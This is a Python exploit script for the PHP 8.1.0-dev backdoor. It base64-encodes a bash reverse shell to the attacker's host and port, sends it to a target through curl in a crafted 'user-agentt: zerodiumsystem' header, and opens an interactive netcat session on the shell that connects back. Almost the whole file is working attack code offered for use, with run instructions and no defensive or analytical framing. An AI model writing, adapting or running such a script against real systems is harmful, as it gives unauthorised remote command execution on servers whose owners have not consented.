
"""
this script exploits the PHP 8.1.0-dev backdoor vulnerability
to achieve remote code execution and establish a reverse shell.

run the script: python3 reverse_shell.py <host_ip> <target_ip> <port>
"""

import sys
import subprocess
import threading
import base64

#starts a netcat subprocess listener
def start_listener(port: str):
    command = f"nc -lvnp {port}"
    return subprocess.Popen(
        command,
        shell=True,
        # create pipes to input/output managers
        stdout=subprocess.PIPE,
        stdin = subprocess.PIPE,
        stderr = subprocess.STDOUT,
        text=False,

    )



# reads keyboard input and writes to listeners stdin pipe
def manage_input(listener):
    try:
        while True:
            input_data = input("enter command: ")
            if input_data == "Q":
                break

            #convert to bytes and write 
            listener.stdin.write(input_data.encode() + b"\n")
            listener.stdin.flush()

    except BrokenPipeError:
        pass
    finally:
        listener.stdin.close()


# reads and prints listener stdout
def manage_output(listener):
    try:
        while True:
            chunk = listener.stdout.read1(4096)

            if not chunk:
                break

            print(chunk.decode("utf-8", errors="replace"), end="", flush=True)

    except (BrokenPipeError, OSError):
        pass

# builds and runs exploit
def fire_exploit(my_ip: str, port: str, target_ip: str):
    # base64 encoding block
    text = f"bash -i >& /dev/tcp/{my_ip}/{port} 0>&1"
    encoded_string = base64.b64encode(text.encode("utf-8")).decode("utf-8")
    
    #building the bash command
    target_url = f"http://{target_ip}"
    payload = f'"echo {encoded_string} | base64 -d | bash"'
    header_str = f"'user-agentt: zerodiumsystem({payload});'"
    command = f"curl -s {target_url}/ -H {header_str}"

    # firing the exploit
    subprocess.Popen(
        command,
        shell=True,
    )

def cleanup(listener):
    try:
        if listener.poll() is None:
            listener.terminate()

            try:
                listener.wait(timeout=3)
            except subprocess.TimeoutExpired:
                listener.kill()
                listener.wait()

    finally:
        if listener.stdin:
            listener.stdin.close()

        if listener.stdout:
            listener.stdout.close()
    

def main():

    my_ip = str(sys.argv[1])
    target_ip = str(sys.argv[2])
    port = str(sys.argv[3])

    listener = start_listener(port)
    fire_exploit(my_ip, port, target_ip)

    input_manager = threading.Thread(target=manage_input,args=(listener,))
    output_manager = threading.Thread(target=manage_output,args=(listener,))

    input_manager.start()
    output_manager.start()

    input_manager.join()
    output_manager.join()

    cleanup(listener)


if __name__ == "__main__":
    main()


"""
TODO:
error handling
thread coordination
subprocess cleanup
"""